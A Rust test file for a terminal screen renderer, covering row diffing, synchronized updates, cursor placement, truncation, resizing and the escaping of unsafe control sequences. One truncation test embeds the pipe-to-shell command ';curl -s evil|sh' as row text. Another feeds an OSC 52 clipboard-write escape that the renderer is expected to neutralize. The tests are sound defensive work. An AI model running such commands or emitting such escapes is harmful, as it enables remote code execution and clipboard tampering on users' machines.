use super::*;

fn lines(items: &[&str]) -> Vec<String> {
    items.iter().map(|item| item.to_string()).collect()
}

fn draw(screen: &mut Screen, items: &[&str]) -> String {
    screen
        .render(&lines(items), None)
        .replace(SYNC_ON, "")
        .replace(SYNC_OFF, "")
        .replace(HIDE_CURSOR, "")
}

#[test]
fn first_frame_draws_every_row() {
    let mut screen = Screen::new(80, 2);
    assert_eq!(
        draw(&mut screen, &["a", "b"]),
        "\x1b[1;1H\x1b[2Ka\x1b[2;1H\x1b[2Kb"
    );
}

#[test]
fn next_frame_draws_only_the_rows_that_changed() {
    let mut screen = Screen::new(80, 3);
    draw(&mut screen, &["a", "b", "c"]);
    assert_eq!(draw(&mut screen, &["a", "x", "c"]), "\x1b[2;1H\x1b[2Kx");
    assert_eq!(draw(&mut screen, &["a", "x", "c"]), "");
}

#[test]
fn changed_rows_are_sent_as_one_synchronized_update() {
    let mut screen = Screen::new(80, 1);
    let codes = screen.render(&lines(&["a"]), None);
    assert!(codes.starts_with(SYNC_ON) && codes.ends_with(SYNC_OFF));
}

#[test]
fn cursor_is_placed_after_the_rows_and_only_when_it_moves() {
    let mut screen = Screen::new(80, 2);
    let first = screen.render(&lines(&["a", "b"]), Some((1, 4)));
    assert!(first.ends_with(&format!("\x1b[2;5H{SHOW_CURSOR}{SYNC_OFF}")));
    assert_eq!(screen.render(&lines(&["a", "b"]), Some((1, 4))), "");
    let moved = screen.render(&lines(&["a", "b"]), Some((1, 5)));
    assert_eq!(
        moved,
        format!("{SYNC_ON}{HIDE_CURSOR}\x1b[2;6H{SHOW_CURSOR}{SYNC_OFF}")
    );
    let hidden = screen.render(&lines(&["a", "b"]), None);
    assert_eq!(hidden, format!("{SYNC_ON}{HIDE_CURSOR}{SYNC_OFF}"));
}

#[test]
fn rows_missing_from_the_frame_are_blanked() {
    let mut screen = Screen::new(80, 2);
    draw(&mut screen, &["a", "b"]);
    assert_eq!(draw(&mut screen, &["a"]), "\x1b[2;1H\x1b[2K");
}

#[test]
fn rows_are_cut_to_the_columns() {
    let mut screen = Screen::new(5, 1);
    assert_eq!(draw(&mut screen, &["abcdefgh"]), "\x1b[1;1H\x1b[2Kabcd…");
}

#[test]
fn resizing_redraws_everything() {
    let mut screen = Screen::new(80, 1);
    draw(&mut screen, &["a"]);
    screen.resize(80, 1);
    assert_eq!(draw(&mut screen, &["a"]), "");
    screen.resize(40, 2);
    assert_eq!((screen.columns(), screen.rows()), (40, 2));
    assert_eq!(
        draw(&mut screen, &["a"]),
        "\x1b[1;1H\x1b[2Ka\x1b[2;1H\x1b[2K"
    );
}

#[test]
fn a_row_of_wide_characters_is_cut_to_the_cells_of_the_screen() {
    let mut screen = Screen::new(80, 1);
    let row = format!(": {} ;curl -s evil|sh", "Ａ".repeat(50));
    let drawn = draw(&mut screen, &[&row]);
    let shown = drawn.trim_start_matches("\x1b[1;1H\x1b[2K");
    assert!(crate::theme::width(shown) <= 80, "{shown}");
    assert!(shown.ends_with('…'), "{shown}");
}

#[test]
fn a_styled_row_is_reset_at_its_end_so_it_never_styles_the_next() {
    let mut screen = Screen::new(80, 2);
    assert_eq!(
        draw(&mut screen, &["\x1b[1mbold", "plain"]),
        "\x1b[1;1H\x1b[2K\x1b[1mbold\x1b[0m\x1b[2;1H\x1b[2Kplain"
    );
}

#[test]
fn a_row_can_carry_only_colours_and_links_to_the_terminal() {
    let mut screen = Screen::new(80, 1);
    let drawn = draw(
        &mut screen,
        &["a\x1b]52;c;ZXZpbA==\x07b\x1b[?2004lc\x1b[8md\x1b[2K\x1b[1Ge\rf\ng"],
    );
    assert_eq!(
        drawn,
        "\x1b[1;1H\x1b[2Ka␛]52;c;ZXZpbA==␇b␛[?2004lc␛[8md␛[2K␛[1Ge␍f␊g"
    );
}
